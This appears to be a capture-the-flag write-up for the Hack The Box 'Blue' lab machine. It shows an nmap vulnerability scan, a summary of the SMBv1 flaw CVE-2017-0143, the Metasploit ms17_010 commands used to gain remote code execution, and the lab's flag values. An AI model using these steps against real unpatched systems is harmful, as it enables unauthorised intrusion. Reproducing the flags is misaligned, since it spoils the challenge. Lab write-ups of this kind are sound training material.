# Blue Machine
![alt text](assets/blue.png)
Link: https://labs.hackthebox.com/achievement/machine/2428697/51
## Tools 
 - Nmap 
 - Metasploit

## Vulnerability
- CVE-2017-0143
    - CVVSv1: 9.8
    - CVVSv2: 8.8 

## Flag 
 - User Flag: 060442f18c52a9f26308e8290e353651
 - Root FLag: 1eb2deb31ec7a0b49fc6c8171005aacd


# Practice
## Scanning
 ### Command 
  <pre>nmap -A 10.10.10.40 -v --script=vuln</pre>

### Results 
![alt text](assets/image.png)

- OS: windows 7
- PORT: 135, 139, 445, 49152, 49153, 49154, 49155, 49156, 49157 (TCP)
- Vulnerability: CVE-2017-0143

### CVE analysis
- 🔥 Summary of CVE-2017-0143
    - Severity: Critical

    - Affected systems: Windows Vista, 7, 8.1, 10, Windows Server 2008/2012/2016

    - Remote exploitation: Yes

    - Authentication required: No – can be exploited without logging in

    - Vulnerability type: Remote Code Execution (RCE)

- 🧨 Technical Details
    - CVE-2017-0143 is a critical vulnerability in the SMBv1 (Server Message Block version 1) protocol implementation in Microsoft Windows.

    - The flaw lies in how SMBv1 handles specially crafted packets.

    - An attacker can send a malicious SMB packet to the target machine and execute arbitrary code remotely (e.g., download malware, open a backdoor, or gain control).

    - Because SMB is used for file and printer sharing, this vulnerability is wormable, meaning it can automatically spread across a network.
-  Reference: 
    - https://nvd.nist.gov/vuln/detail/cve-2017-0143
    - https://www.exploit-db.com/exploits/

## Attack

### Start
<pre>
$ msfconsole
</pre>

### Search CVE
<pre>
$ Search ms17_010
</pre>
![alt text](assets/image-1.png)

### Exploit
<pre>
$ use 0
$ set RHOST 10.10.10.40
$ set LHOST LHOST 10.10.14.27
$ run
</pre>
![alt text](assets/image-2.png)

# Find FLags
-   User Flag: C:\Users\haris\Desktop\user.txt
-   Root Flag: C:\Users\Administrator\Desktop\root.txt